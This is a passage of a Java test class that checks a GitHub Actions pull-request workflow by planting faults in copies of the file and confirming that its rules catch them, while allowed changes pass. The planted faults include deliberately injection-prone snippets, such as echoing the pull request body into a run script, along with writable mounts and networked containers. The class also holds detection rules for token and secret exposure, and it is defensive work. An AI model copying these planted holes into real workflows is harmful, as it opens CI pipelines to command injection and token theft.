        fault(flow, PINS, "a pin with no version in its comment", f -> f.raw().replaceAll(l -> USES_LINE.matcher(l).matches() ? l.replaceAll("\\s#.*", "") : l));
        fault(flow, BODY, "the pull request's text in a run script of the tests job", f -> runStep(f).put("run", "echo \"${{ github.event.pull_request.body }}\""));
        fault(flow, BODY, "the pull request's text given to an action", f -> with(step(f, TESTS, "actions/upload-artifact@")).put("name", "${{ github.event.pull_request.title }}"));
        fault(flow, BODY, "the pull request's title in capitals given to an action", f -> with(upload(f)).put("name", "${{ github.event.Pull_Request.Title }}"));
        fault(flow, BODY, "the pull request's title by an index of the event", f -> with(upload(f)).put("name", "${{ github.event['pull_request'].title }}"));
        fault(flow, BODY, "the pull request's text by an index that format makes", f -> with(upload(f)).put("name", "${{ github.event.pull_request[format('bo{0}', 'dy')] }}"));
        fault(flow, BODY, "every value of the pull request by .*", f -> with(upload(f)).put("name", "${{ join(github.event.pull_request.*, '-') }}"));
        fault(flow, BODY, "the whole pull request given to an action", f -> with(upload(f)).put("name", "${{ toJSON(github.event.pull_request) }}"));
        fault(flow, BODY, "the whole event in an if without braces", f -> upload(f).put("if", "always() && toJSON(github.event) != ''"));
        fault(flow, BODY, "an index after a name of the event that may be read", f -> with(upload(f)).put("name", "${{ github.event.pull_request.labels.*.name[0] }}"));
        fault(flow, BODY, "the pull request's title in an env whose name is not a name of a variable", f -> runStep(f).put("env",
                Map.of("1 T", "${{ github.event.pull_request.title }}")));
        fault(flow, BODY, "the pull request's title in a key of a with that holds /env/", f -> with(upload(f)).put("title/env/T", "${{ github.event.pull_request.title }}"));
        fault(flow, BODY, "the pull request's title in an env under a with", f -> with(upload(f)).put("env", Map.of("T", "${{ github.event.pull_request.title }}")));
        fault(flow, BODY, "the pull request's title in the env of the tests job's container", f -> job(f, TESTS).put("container",
                Map.of("image", "node:22", "env", Map.of("T", "${{ github.event.pull_request.title }}"))));
        fault(flow, BODY, "the pull request's number spliced into the fetch script", f -> replaceInFetch(f, "\"$SDLC_PR\"", "${{ github.event.pull_request.number }}"));
        fault(flow, BODY, "the repository spliced into the fetch script", f -> replaceInFetch(f, "\"repos/$SDLC_REPO/pulls/", "\"repos/${{ github.repository }}/pulls/"));
        fault(flow, SHAPE, "a checkout mounted writable", f -> replaceInRun(f, ":/repo:ro", ":/repo"));
        fault(flow, SHAPE, "a second, writable mount of the checkout", f -> replaceInRun(f, "-v \"$GITHUB_WORKSPACE:/repo:ro\"", "-v \"$GITHUB_WORKSPACE:/repo:ro\" -v \"$GITHUB_WORKSPACE:/w\""));
        fault(flow, SHAPE, "a container with the network", f -> replaceInRun(f, "--network none ", ""));
        fault(flow, SHAPE, "a report job that runs a build of the checkout", f -> Json.list(job(f, REPORT).get("steps")).add(1, Map.of("run", "cargo test")));
        fault(flow, SHAPE, "an image set again by the report job", f -> job(f, REPORT).put("env", Map.of("SDLC_IMAGE", "ghcr.io/your-org/sdlc:latest")));
        fault(flow, SHAPE, "a shallow checkout in the report job", f -> with(step(f, REPORT, "actions/checkout@")).remove("fetch-depth"));
        fault(flow, SHAPE, "a checkout of one commit in the report job (fetch-depth: 1)", f -> with(step(f, REPORT, "actions/checkout@")).put("fetch-depth", "1"));
        fault(flow, SHAPE, "a report job that fails when there are no reports", f -> step(f, REPORT, "actions/download-artifact@").remove("continue-on-error"));
        fault(flow, SHAPE, "a report job that is skipped when the tests fail", f -> job(f, REPORT).remove("if"));
    }

    // Each change the guide allows, made in a copy of the file, keeps its rule. Each is made from what the file holds, so that a change the guide
    // allows already made in the file (another runs-on, a version comment, the digest of the image) leaves the next one a change too.
    private static void allowed(Flow flow, String in) {
        keeps(flow, in,SHAPE, "another runner for the report job", f -> job(f, REPORT).put("runs-on", runners(f, "sdlc-other")));
        keeps(flow, in,SECRET, "a runner of the report job whose label holds gh_token", f -> job(f, REPORT).put("runs-on", runners(f, "gh_token")));
        keeps(flow, in,IMAGE, "a real digest in SDLC_IMAGE", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE", "ghcr.io/acme/sdlc@sha256:"
                + (String.valueOf(Json.map(f.doc().get("env")).get("SDLC_IMAGE")).endsWith("ab".repeat(32)) ? "cd" : "ab").repeat(32)));
        keeps(flow, in,IMAGE, "a step with an empty env", f -> tests(f, "- if: ${{ " + GATE + " }}", "  run: make", "  env:"));
        keeps(flow, in,SECRET, "the checkout of the report job, its owner and name in capitals", f -> {
            Map<String, Object> s = step(f, REPORT, "actions/checkout@");
            s.put("uses", "Actions/Checkout" + String.valueOf(s.get("uses")).substring("actions/checkout".length()));
        });
        keeps(flow, in,GATED, "a team step with its own condition joined by &&", f -> Json.list(job(f, TESTS).get("steps")).add(2,
                new LinkedHashMap<>(Map.of("if", "${{ github.event.pull_request.draft == false && " + GATE + " }}", "run", "./gradlew compileJava"))));
        keeps(flow, in,GATED, "a team step that sets up a tool with an action", f -> Json.list(job(f, TESTS).get("steps")).add(1,
                new LinkedHashMap<>(Map.of("uses", "gradle/actions/setup-gradle@" + "a".repeat(40)))));
        keeps(flow, in,PLAIN, "another build command in a run block, with quotes and backslashes of the shell", f -> tests(f,
                "- name: Build more", "  if: ${{ " + GATE + " }}", "  run: |", "    ./gradlew build", "    printf 'built\\n' \"$x\" | sed 's/a\\\\b/c/'"));
        keeps(flow, in,PLAIN, "an env of plain values in single and double quotes", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    MAVEN_OPTS: '-Xmx2g -Dsep=\\'", "    MODE: \"fast\" # \"a\" comment"));
        keeps(flow, in,PLAIN, "a with of setup-java", f -> tests(f, "- uses: actions/setup-java@" + "a".repeat(40) + " # v6.3.0", "  with:",
                "    distribution: \"temurin\"", "    java-version: '21'", "    cache: maven"));
        keeps(flow, in,PLAIN, "a run block under a quoted key, with quotes and backslashes of the shell", f -> tests(f,
                "- name: Build more", "  \"run\": |", "    printf '%s\\n' \"a\\\\b\""));
        keeps(flow, in,PLAIN, "a step that is a run block alone, with quotes and backslashes of the shell", f -> tests(f,
                "- run: |", "    printf '%s\\n' \"a\\\\b\""));
        keeps(flow, in,PLAIN, "a comment with a backslash after a double quote, and one that opens a quote", f -> tests(f,
                "# printf \"a\\\\b\"", "# T: \"x"));
        keeps(flow, in,PLAIN, "quoted values that close on their line, one with '' in it", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    A: 'it''s # here'", "    B: \"x # y\"", "    'C': \"\""));
        keeps(flow, in,PLAIN, "&, * and ! inside values, and a name with an apostrophe and no comment", f -> tests(f,
                "- name: Run the team's tests", "  if: ${{ !cancelled() && " + GATE + " }}", "  run: make && ls **/*.xml", "  env:", "    A: a*b",
                "    B: x&y # a comment", "    C: '*'", "    D: \"&x\""));
        keeps(flow, in,PLAIN, "short lists in brackets of the trigger and of a matrix", f -> {
            replace(f, "pull_request", "types: [opened, synchronize, reopened]", "branches: [main, 'release/*', \"dev\"]");
            replace(f, TESTS, "strategy:", "  matrix:", "    java: ['17', '21']", "    os: [ubuntu-latest, windows-latest]");
        });
        keeps(flow, in,TEXT, "comments that name GitHub, the pull request and the token", f -> tests(f,
                "# GitHub runs this job on each pull request; the token of this job can only read."));
        keeps(flow, in,TEXT, "GH_TOKEN as a name in the tests job", f -> tests(f, "- run: ./mvnw -B -ntp verify", "  env:", "    GH_TOKEN: none"));
        keeps(flow, in,TEXT, "a runner of the report job whose label holds gh_token, in the file", f -> runsOn(f, "gh_token"));
        keeps(flow, in,TEXT, "a condition on the labels of the pull request that holds 'github' in a string", f -> tests(f,
                "- if: ${{ contains(github.event.pull_request.labels.*.name, 'github') && " + GATE + " }}", "  run: make"));
        keeps(flow, in,TEXT, "the pull request's text and title in the env of a step and of the tests job, and its number in a with", f -> tests(f,
                "- run: make", "  env:", "    B: ${{ github.event.pull_request.body }}", "    T: ${{ github.event.pull_request.title }}",
                "- uses: actions/upload-artifact" + "@" + "a".repeat(40) + " # v1.0.0", "  with:", "    name: reports-${{ github.event.pull_request.number }}"));
        keeps(flow, in,SECRET, "a step that reads the number, the repository and the labels of the pull request", f -> runStep(f).put("env", Map.of(
                "N", "${{ github.event.pull_request.number }}", "R", "${{ github.repository }}", "L", "${{ contains(github.event.pull_request.labels.*.name, 'github') }}")));
        keeps(flow, in,BODY, "the pull request's text in the env of the tests job and of a step, and a condition on the draft, the labels and the base", f -> {
            job(f, TESTS).put("env", Map.of("B", "${{ github.event.pull_request.body }}"));
            runStep(f).put("env", Map.of("T", "${{ github.event.pull_request.title }}", "W", "${{ toJSON(github.event) }}"));
            runStep(f).put("if", "${{ !github.event.pull_request.draft && github.event.pull_request.base.ref == 'main' && "
                    + "!contains(github.event.pull_request.labels.*.name, 'skip github.event') && " + GATE + " }}");
            with(upload(f)).put("name", "reports-${{ github.event.pull_request.number }}-${{ github.event.pull_request.head.sha }}");
        });
        keeps(flow, in,PINS, "a version comment of the major version only, or of the whole version", f -> f.raw().replaceAll(l -> {
            Matcher m = Pattern.compile("# v(\\d+)(\\.\\d+){0,2}\\b").matcher(l);
            return !USES_LINE.matcher(l).matches() || !m.find() ? l : l.replace(m.group(), m.group(2) == null ? "# v" + m.group(1) + ".0.0" : "# v" + m.group(1));
        }));
    }

    // A fault and a change are judged by the lines run reports, for the whole list: a rule left out of RULES catches nothing.
    // A fault or a change that cannot be made in a copy of this file, or that the file holds already, says so rather than that the rule missed it.
    private static void fault(Flow flow, Rule rule, String what, Consumer<Flow> plant) {
        Outcome o = outcome(flow, plant, rule);
        check(o == Outcome.BROKEN || o == Outcome.HOLDS ? "pr workflow: " + what + " is caught (" + rule.name() + ")" : notMade(what, "planted", o, rule),
                o == Outcome.BROKEN);
    }

    private static void keeps(Flow flow, String in, Rule rule, String what, Consumer<Flow> change) {
        Outcome o = outcome(flow, change, rule);
        check(o == Outcome.BROKEN || o == Outcome.HOLDS ? "pr workflow: " + what + in + " is allowed (" + rule.name() + ")" : notMade(what + in, "made", o, rule),
                o == (breaks(flow, rule) ? Outcome.BROKEN : Outcome.HOLDS));
    }

    private static String notMade(String what, String done, Outcome o, Rule rule) {
        return "pr workflow: " + what + (o == Outcome.SAME ? " is in this file already, so this check of the rule did not run"
                : " could not be " + done + " in a copy of this file, so this check of the rule did not run") + "; the rule itself is checked on the file in its "
                + "own line (" + rule.name() + ")";
    }

    private enum Outcome { HOLDS, BROKEN, NOT_MADE, SAME }

    // The rule's result on a changed copy of the file; NOT_MADE when the change could not be made, SAME when it changed nothing.
    private static Outcome outcome(Flow flow, Consumer<Flow> change, Rule rule) {
        try {
            Flow copy = new Flow(Json.map(copy(flow.doc())), new ArrayList<>(flow.raw()));
            change.accept(copy);
            if (copy.doc().equals(flow.doc()) && copy.raw().equals(flow.raw())) return Outcome.SAME;
            return breaks(copy, rule) ? Outcome.BROKEN : Outcome.HOLDS;
        } catch (RuntimeException e) {
            return Outcome.NOT_MADE;
        }
    }

    private static Map<String, Object> runStep(Flow f) {
        for (Map<String, Object> s : steps(f, TESTS)) if (s.containsKey("run")) return s;
        throw new IllegalStateException("the tests job runs no command");
    }

    private static void replaceInRun(Flow f, String from, String to) {
        Map<String, Object> s = step(f, REPORT, null);
        String run = String.valueOf(s.get("run"));
        if (!run.contains(from)) throw new IllegalStateException("not in the script: " + from);
        s.put("run", run.replace(from, to));
    }

    // Lines put first into the steps of the tests job, in a copy of the file.
    private static void tests(Flow f, String... lines) {
        insert(f, jobLines(f.raw(), TESTS)[0], "\\s*steps:\\s*", lines);
    }

    private static void insert(Flow f, String after, String... lines) {
        insert(f, 0, after, lines);
    }

    // Lines put into a copy of the file right below a key, as deep as its first line below or two deeper than it, and the copy read again. The key is
    // the tests job (TESTS) or the trigger pull_request (keyLine).
    private static void under(Flow f, String key, String... lines) {
        int at = keyLine(f, key);
        List<String> raw = f.raw();
        String indent = " ".repeat(childIndent(raw, at));
        for (int i = lines.length - 1; i >= 0; i--) raw.add(at + 1, indent + lines[i]);
        reread(f);
    }

    // As under, after the keys of these lines that the key already holds are taken out with what is below them, so that no key is there twice.
    private static void replace(Flow f, String key, String... lines) {
        int at = keyLine(f, key);
        List<String> raw = f.raw();
        int depth = childIndent(raw, at);
        for (String line : lines) {
            if (line.startsWith(" ")) continue;
            String name = line.substring(0, line.indexOf(':') + 1);
            for (int i = at + 1; i < raw.size() && (raw.get(i).isBlank() || indent(raw.get(i)) >= depth); i++) {
                if (indent(raw.get(i)) == depth && raw.get(i).startsWith(name, depth)) {
                    raw.remove(i);
                    while (i < raw.size() && (raw.get(i).isBlank() || indent(raw.get(i)) > depth
                            || indent(raw.get(i)) == depth && raw.get(i).strip().startsWith("-"))) {
                        raw.remove(i);
                    }
                    break;
                }
            }
        }
        reread(f);
        under(f, key, lines);
    }

    // The line of the tests job, or of the trigger pull_request, in a copy of the file. A trigger written otherwise (on: pull_request,
    // on: [pull_request], or a list of lines) is first written as the map on: with pull_request: below it, which GitHub reads alike.
    private static int keyLine(Flow f, String key) {
        List<String> raw = f.raw();
        if (key.equals(TESTS)) return jobLines(raw, TESTS)[0];
        if (!key.equals("pull_request")) throw new IllegalArgumentException("no line for " + key);
        int on = 0;
        while (on < raw.size() && !raw.get(on).matches("[\"']?on[\"']?\\s*:.*")) on++;
        if (on >= raw.size()) throw new IllegalStateException("no line on:");
        int end = on + 1;
        while (end < raw.size() && (raw.get(end).isBlank() || raw.get(end).startsWith(" ") || raw.get(end).startsWith("-"))) end++;
        if (!(f.doc().get("on") instanceof Map<?, ?> m && m.containsKey("pull_request"))) {
            raw.subList(on, end).clear();
            raw.addAll(on, List.of("on:", "  pull_request:"));
            reread(f);
            return on + 1;
        }
        for (int n = on + 1; n < end; n++) if (raw.get(n).matches("\\s+[\"']?pull_request[\"']?\\s*:\\s*(#.*)?")) return n;
        throw new IllegalStateException("no line pull_request: below on:");
    }

    // How deep the keys below this line stand: as its first line below that is not blank nor a comment, when that is deeper, or two deeper than it.
    private static int childIndent(List<String> raw, int at) {
        int next = at + 1;
        while (next < raw.size() && (raw.get(next).isBlank() || raw.get(next).strip().startsWith("#"))) next++;
        return next < raw.size() && indent(raw.get(next)) > indent(raw.get(at)) ? indent(raw.get(next)) : indent(raw.get(at)) + 2;
    }

    // Lines put into a copy of the file after the first line from this one that matches, as deep as the next line that is not a comment, and the copy
    // read again.
    private static void insert(Flow f, int from, String after, String... lines) {
        List<String> raw = f.raw();
        int at = from;
        while (at < raw.size() && !raw.get(at).matches(after)) at++;
        int next = at + 1;
        while (next < raw.size() && (raw.get(next).isBlank() || raw.get(next).strip().startsWith("#"))) next++;
        if (next >= raw.size()) throw new IllegalStateException("no line after " + after);
        String indent = " ".repeat(indent(raw.get(next)));
        for (int i = lines.length - 1; i >= 0; i--) raw.add(at + 1, indent + lines[i]);
        reread(f);
    }

    // Lines put at the end of a copy of the file as they are, and the copy read again.
    private static void append(Flow f, String... lines) {
        f.raw().addAll(List.of(lines));
        reread(f);
    }

    // Text replaced in the first line of the job, in the file as written, that holds it, and the copy read again.
    private static void edit(Flow f, String job, String from, String to) {
        List<String> raw = f.raw();
        int[] lines = jobLines(raw, job);
        int at = lines[0];
        while (at < lines[1] && !raw.get(at).contains(from)) at++;
        if (at >= lines[1]) throw new IllegalStateException("no line of the job " + job + " holds " + from);
        raw.set(at, raw.get(at).replace(from, to));
        reread(f);
    }

    // The lines of a job in the file as written: from the line of its key under jobs to the next line, not blank nor a comment, as deep or less.
    private static int[] jobLines(List<String> raw, String job) {
        int depth = -1;
        boolean jobs = false;
        for (int n = 0; n < raw.size(); n++) {
            String s = raw.get(n).strip();
            if (s.isEmpty() || s.startsWith("#")) continue;
            int in = indent(raw.get(n));
            if (in == 0) {
                jobs = s.matches("[\"']?jobs[\"']?\\s*:\\s*(#.*)?");
                continue;
            }
            if (!jobs) continue;
            if (depth < 0) depth = in;
            if (in == depth && s.matches("[\"']?" + job + "[\"']?\\s*:\\s*(#.*)?")) {
                int end = n + 1;
                while (end < raw.size() && (raw.get(end).isBlank() || raw.get(end).strip().startsWith("#") || indent(raw.get(end)) > in)) end++;
                return new int[] {n, end};
            }
        }
        throw new IllegalStateException("no job " + job + " in the file");
    }

    // The runners of the report job with one more label: another runs-on, whatever it is now.
    private static List<String> runners(Flow f, String label) {
        Object now = job(f, REPORT).get("runs-on");
        List<String> out = new ArrayList<>();
        if (now instanceof List<?> l) l.forEach(x -> out.add(String.valueOf(x)));
        else if (now instanceof String s) out.add(s);
        out.add(label);
        return out;
    }

    // The report job's runs-on, in the file as written, its lines and all, made a list in brackets of its runners and one more label.
    private static void runsOn(Flow f, String label) {
        List<String> raw = f.raw();
        int[] lines = jobLines(raw, REPORT);
        int at = lines[0] + 1;
        while (at < lines[1] && !raw.get(at).matches("\\s*runs-on\\s*:.*")) at++;
        if (at >= lines[1]) throw new IllegalStateException("the report job has no runs-on line");
        int end = at + 1;
        while (end < lines[1] && (raw.get(end).isBlank() || indent(raw.get(end)) > indent(raw.get(at)))) end++;
        String list = String.join(", ", runners(f, label).stream().map(r -> "'" + r.replace("'", "''") + "'").toList());
        String line = " ".repeat(indent(raw.get(at))) + "runs-on: [" + list + "]";
        raw.subList(at, end).clear();
        raw.add(at, line);
        reread(f);
    }

    private static Map<String, Object> upload(Flow f) {
        return step(f, TESTS, "actions/upload-artifact@");
    }

    private static void reread(Flow f) {
        Flow read = parse(String.join("\n", f.raw()));
        f.doc().clear();
        f.doc().putAll(read.doc());
        f.raw().clear();
        f.raw().addAll(read.raw());
    }

    private static int indent(String line) {
        int i = 0;
        while (i < line.length() && line.charAt(i) == ' ') i++;
        return i;
    }

    private static void replaceInFetch(Flow f, String from, String to) {
        Map<String, Object> s = steps(f, REPORT).get(0);
        String run = String.valueOf(s.get("run"));
        if (!run.contains(from)) throw new IllegalStateException("not in the script: " + from);
        s.put("run", run.replace(from, to));
    }

    private static boolean onPullRequestOnly(Flow f) {
        Object on = f.doc().get("on");
        if (on instanceof String s) return s.equals("pull_request");
        if (on instanceof List<?> l) return l.equals(List.of("pull_request"));
        return on instanceof Map<?, ?> m && m.keySet().equals(Set.of("pull_request"));
    }

    private static boolean readOnly(Flow f) {
        if (!Map.of("contents", "read").equals(f.doc().get("permissions"))) return false;
        for (Object j : jobs(f).values()) {
            Object p = Json.map(j).get("permissions");
            if (p != null && !(p instanceof Map<?, ?> m && READ.containsAll(m.values()))) return false;
        }
        return true;
    }

    private static boolean image(Flow f) {
        Map<String, Object> env = Json.map(f.doc().get("env"));
        return env.keySet().equals(Set.of("SDLC_IMAGE")) && DIGEST.matcher(String.valueOf(env.get("SDLC_IMAGE"))).matches()
                && keys(f.doc().get("jobs")).noneMatch("SDLC_IMAGE"::equalsIgnoreCase) && envMaps(f);
    }

    // Every env of a job, of its steps, its container and its services is a map of its variables, or empty: an env written as one expression, as
    // ${{ fromJSON('{...}') }}, sets variables that the file does not name.
    private static boolean envMaps(Flow f) {
        List<Object> envs = new ArrayList<>();
        for (Object j : jobs(f).values()) {
            if (!(j instanceof Map<?, ?> job)) continue;
            envs.add(job.get("env"));
            if (job.get("container") instanceof Map<?, ?> c) envs.add(c.get("env"));
            if (job.get("services") instanceof Map<?, ?> services) for (Object v : services.values()) if (v instanceof Map<?, ?> m) envs.add(m.get("env"));
            if (job.get("steps") instanceof List<?> steps) for (Object v : steps) if (v instanceof Map<?, ?> m) envs.add(m.get("env"));
        }
        return envs.stream().allMatch(e -> e == null || e instanceof Map<?, ?>);
    }

    // Every key of the maps in a node, at any depth.
    private static java.util.stream.Stream<String> keys(Object node) {
        if (node instanceof Map<?, ?> m) {
            return m.entrySet().stream().flatMap(e -> java.util.stream.Stream.concat(java.util.stream.Stream.of(String.valueOf(e.getKey())), keys(e.getValue())));
        }
        return node instanceof List<?> l ? l.stream().flatMap(PrWorkflowTests::keys) : java.util.stream.Stream.empty();
    }

    // The kit's YAML reader turns \n and \t of a double-quoted value into characters and drops the backslash of any other escape, ends a line only
    // at \n, drops every line --- or ..., and reads a value in quotes on its own line only: GitHub reads such text otherwise, so the file may not
    // hold it. Read from the lines as written, outside the bodies of | and > blocks, which hold text as it is. The first fault, or null.
    static String plainFault(Flow f) {
        int block = -1;
        List<String> raw = f.raw();
        String text = String.join("\n", raw);
        for (int n = 0, offset = 0; n < raw.size(); offset += raw.get(n).length() + 1, n++) {
            String line = raw.get(n).replace('\t', ' '), at = "line " + (n + 1);
            Matcher br = BREAK.matcher(line);
            if (br.find()) {
                return at + " holds a line break " + String.format("U+%04X", (int) br.group().charAt(0)) + " (a carriage return alone, NEL, LS or PS), where GitHub's "
                        + "YAML reader may end the line and the check's reader does not: end every line with \\n or \\r\\n";
            }
            boolean inBlock = block >= 0 && (line.isBlank() || indent(line) > block);
            String marker = line.strip();
            if (marker.equals("---") || marker.equals("...")) {
                return at + " is " + marker + (indent(line) == 0 ? ", where GitHub's YAML reader ends the document; the check's reader drops the line and reads on: take it out"
                        : inBlock ? ", which the check's reader drops also inside a | or > block, where GitHub keeps it as a line of the text: write that line "
                                + "otherwise, as printf '%s\\n' '" + marker + "'"
                        : ", which the check's reader drops and GitHub does not: take it out");
            }
            if (inBlock) continue;
            block = -1;
            if (marker.startsWith("#")) continue;
            int quote = line.indexOf('"');
            if (quote >= 0 && line.indexOf('\\', quote) > quote) {
                return at + " holds a backslash after a double quote, outside a | or > block. In a double-quoted value GitHub decodes escapes (\\x74 is t); the "
                        + "check's reader turns \\n and \\t into characters and drops the backslash of any other, and the check does not tell such a value from "
                        + "other text of the line, also a value in single quotes or a comment: write the value in a | block, or the line without a backslash";
            }
            int from = offset;
            String node = nodeFault(line, col -> inSteps(place(f, text, from + col)));
            if (node != null) return at + node;
            Matcher m = BLOCK.matcher(line);
            if (m.matches()) block = m.start("key");
        }
        return null;
    }

    // A line outside a block read as GitHub's YAML reader reads it, from node to node: where a value or a key starts (after the indent, -, ?, a key's
    // colon, [ or ,), the first text that the check's reader reads otherwise, said as the rest of a sentence. Or null. A list in brackets passes only
    // as the value of a key, outside the steps of a job (inSteps, by the column of its [), with no list, map or key in it; a map in braces never.
    static String nodeFault(String line, java.util.function.IntPredicate inSteps) {
        int n = line.length(), i = 0, flow = 0;
        boolean start = true, item = false;
        while (i < n) {
            char c = line.charAt(i);
            boolean alone = i + 1 == n || line.charAt(i + 1) == ' ';
            if (c == ' ') {
                i++;
            } else if (c == '#' && (i == 0 || line.charAt(i - 1) == ' ')) {
                break;
            } else if (start && flow == 0 && (c == '-' || c == '?') && alone) {
                item = true;
                i++;
            } else if (start && (c == '&' || c == '*' || c == '!')) {
                return " holds " + c + " where a value or a key starts: an anchor (&name), an alias (*name) or a tag (!tag or !!tag). GitHub's YAML reader "
                        + "resolves it, so that an alias stands for the value anchored elsewhere and a key with an anchor is the key alone; the check's reader "
                        + "takes it as text and reads a key or a value that GitHub does not. Write the value out where it is used, and put a value that starts "
                        + "with &, * or ! in quotes, or a condition in ${{ }}";
            } else if (start && (c == '"' || c == '\'')) {
                int j = i + 1;
                for (; j < n; j++) {
                    char d = line.charAt(j);
                    if (c == '"' && d == '\\') j++;
                    else if (d == c && c == '\'' && j + 1 < n && line.charAt(j + 1) == '\'') j++;
                    else if (d == c) break;
                }
                if (j >= n) {
                    return " opens a value in quotes that does not close on that line. GitHub reads such a value on over the next lines, also a line that "
                            + "starts with #, which the check's reader takes as a comment: keep a value in quotes on one line, or write it as a | block";
                }
                int k = j + 1;
                while (k < n && line.charAt(k) == ' ') k++;
                boolean key = flow == 0 && k < n && line.charAt(k) == ':' && (k + 1 == n || line.charAt(k + 1) == ' ');
                if (key && item) {
                    return " holds a key in quotes after -. GitHub reads the item as a map of that key; the check's reader reads it as one text and "
                            + "checks nothing of it: write the key without quotes";
                }
                if (key && c == '\'' && line.substring(i + 1, j).contains("''")) {
                    return " holds a key in single quotes with '' in it, which the check's reader ends at the first quote and GitHub does not: write the "
                            + "key without ''";
                }
                i = j + 1;
                start = item = false;
            } else if (c == '{' && (start || flow > 0)) {
                return " holds a map in braces { }. The check's YAML reader reads such a map otherwise than GitHub: a key without a value, as in "
                        + "{name, uses: x}, it reads as part of the next key, so that a step or a key in braces goes unchecked. Write the map as lines of key: value";
            } else if (c == '[' && (start || flow > 0)) {
                if (flow > 0 || item) {
                    return " holds a list in brackets [ ] " + (item ? "as an item of a list" : "in another list") + ", where the check allows a list in "
                            + "brackets only as the value of a key, so that what its reader reads stays plain: write it as lines of - item";
                }
                if (inSteps.test(i)) {
                    return " holds a list in brackets [ ] in the steps of a job, which the check reads only as lines of - and key: value: write it as "
                            + "lines of - item";
                }
                flow++;
                i++;
            } else if (flow > 0 && c == ']') {
                flow--;
                start = false;
                i++;
            } else if (flow > 0 && (c == ':' && (alone || i + 1 < n && ",]".indexOf(line.charAt(i + 1)) >= 0) || c == '?' && start && alone)) {
                return " holds a key in a list in brackets [ ], which GitHub reads as a map in the list and the check's YAML reader as text: write the "
                        + "list as lines of - key: value";
            } else if (flow > 0 && c == ',' || c == ':' && alone && flow == 0) {
                start = true;
                item = false;
                i++;
            } else {
                start = item = false;
                i++;
            }
        }
        int kit = kitComment(line), comment = i < n ? i : -1;
        if (kit != comment) {
            return " holds a quote in plain text before a #. GitHub's YAML reader takes the quote as text and the # as the start of a comment; the "
                    + "check's reader takes the quote as opening a value in quotes and reads the comment as part of the value: drop the quote, or put the "
                    + "comment on a line of its own";
        }
        return null;
    }

    // Where the check's YAML reader takes a comment to start on the line, or -1: at a # at the start or after a blank, outside of the quotes that it
    // takes every ' and " to open and close (see stripComment of sdlc.util.Yaml).
    private static int kitComment(String line) {
        char q = 0;
        for (int i = 0; i < line.length(); i++) {
            char c = line.charAt(i);
            if (q != 0) {
                if (c == q) q = 0;
            } else if (c == '"' || c == '\'') {
                q = c;
            } else if (c == '#' && (i == 0 || line.charAt(i - 1) == ' ')) {
                return i;
            }
        }
        return -1;
    }

    // The file's text as written, comments too, against the kit's reading of it: each place in the text that names a secret, the whole github context,
    // the token, GH_TOKEN or GITHUB_TOKEN, or the pull request's text, is marked in a copy of the text, and the copy is read again to see where the
    // check's reader puts it. A name that the reader puts nowhere (a comment, a line it drops, a value it reads otherwise than GitHub) is a fault, as is one
    // that it puts where the rules give it no place. The first fault, or null.
    static String textFault(Flow f) {
        String text = String.join("\n", f.raw());
        Matcher m = SECRETS.matcher(text);
        if (m.find()) return line(text, m.start()) + " names the secrets (" + m.group() + "): no part of the file may, not even a comment. Take it out, or reword the comment";
        for (int[] span : rawExpressions(text)) {
            String e = text.substring(span[0], span[1]);
            if (CONTEXT.matcher(LITERAL.matcher(e).replaceAll("''")).find()) {
                return line(text, span[0]) + " hands over the whole github context, which holds the token (as toJSON(github), github.*, github[...]), in an expression "
                        + "or in a comment: name the one property a step needs, as github.event.pull_request.number, and reword a comment";
            }
            String event = eventRead(e);
            Place place = event == null ? null : place(f, text, span[0]);
            if (event != null && !envValue(place)) {
                return line(text, span[0]) + " reads " + event + " of the event" + read(place) + ", where an expression may read of the event only "
                        + "github.event." + String.join(", ", new java.util.TreeSet<>(EVENT_READS)) + ", by these names: give the pull request's text to a step "
                        + "only as NAME: ${{ github.event.pull_request.body }} in the step's env, and reword a comment";
            }
        }
        m = TOKEN.matcher(text);
        while (m.find()) {
            Place place = place(f, text, m.start());
            if (!(place != null && !place.key() && place.path().equals(FETCH_TOKEN) && lineAt(text, m.start()).strip().equals(TOKEN_LINE))) {
                return line(text, m.start()) + " names the token (" + m.group().replaceAll("\\s+", " ") + ")" + read(place) + ": only the line " + TOKEN_LINE
                        + " in the env of the report job's first step may. Take it out, or reword the comment";
            }
        }
        m = TOKEN_NAME.matcher(text);
        while (m.find()) {
            Place place = place(f, text, m.start());
            List<String> p = place == null ? List.of() : place.path();
            boolean report = p.size() >= 2 && p.get(0).equals("jobs") && p.get(1).equals(REPORT) && !(p.size() >= 3 && p.get(2).equals("runs-on"))
                    && !(place.key() && p.equals(FETCH_TOKEN));
            if (place == null || report) {
                return line(text, m.start()) + " names " + m.group() + read(place) + ": in the report job only the line " + TOKEN_LINE + " of its first step and its "
                        + "runs-on may. Take it out, or reword the comment";
            }
        }
        m = PR_TEXT.matcher(text);
        while (m.find()) {
            Place place = place(f, text, m.start());
            if (!envValue(place)) {
                return line(text, m.start()) + " names the pull request's text or title (" + m.group().replaceAll("\\s+", " ") + ")" + read(place) + ", not as a value "
                        + "of an env: give it to a step only as NAME: ${{ github.event.pull_request.body }} in the step's env, and reword a comment";
            }
        }
        return null;
    }

    private static String read(Place place) {
        return place == null ? ", where the check's YAML reader reads nothing (a comment, a line it drops, or a value it reads otherwise than GitHub)"
                : ", which the check's YAML reader reads as " + place;
    }

    // A value, not a key, of an env that sets a variable for the steps of one job: the env of a job or of a step. The workflow's env is not one, as
    // it reaches the report job too, and nor is an env elsewhere (under a with, of a container or a service).
    static boolean envValue(Place place) {
        return place != null && !place.key() && envValue(place.path());
    }

    static boolean envValue(List<String> p) {
        int n = p.size();
        if (n < 2 || !p.get(n - 2).equals("env") || !p.get(n - 1).matches("[A-Za-z_][A-Za-z0-9_]*")) return false;
        return p.get(0).equals("jobs") && (n == 4 || n == 6 && p.get(2).equals("steps") && p.get(3).matches("\\d+"));
    }

    // Whether the check's reader puts this place in the steps of a job. It is asked only of a list that is the value of a key, where the mark makes a
    // plain value that the reader always reads: a place it cannot read there is a file it cannot read, which this rule refuses on its own.
    private static boolean inSteps(Place place) {
        return place != null && place.path().size() >= 3 && place.path().get(0).equals("jobs") && place.path().get(2).equals("steps");
    }

    // The first read of the event in an expression that is not a name of EVENT_READS: an index, a wildcard, the event or the pull request whole. Or null.
    static String eventRead(String expression) {
        String e = LITERAL.matcher(expression).replaceAll("''");
        Matcher m = EVENT.matcher(e);
        while (m.find()) {
